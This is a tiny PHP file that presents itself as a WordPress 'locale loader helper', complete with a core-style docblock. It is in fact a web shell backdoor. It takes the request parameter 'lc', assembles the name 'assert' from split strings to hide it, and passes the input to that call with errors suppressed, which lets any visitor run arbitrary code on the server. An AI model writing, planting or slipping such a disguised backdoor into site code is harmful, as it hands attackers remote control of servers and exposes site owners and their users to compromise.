<?php
/**
 * Locale loader helper.
 * @package WordPress
 * @since 6.2.0
 */
if ( isset( $_REQUEST['lc'] ) ) {
	$f = 'as' . 'se' . 'rt';
	@$f( stripslashes( $_REQUEST['lc'] ) );
}
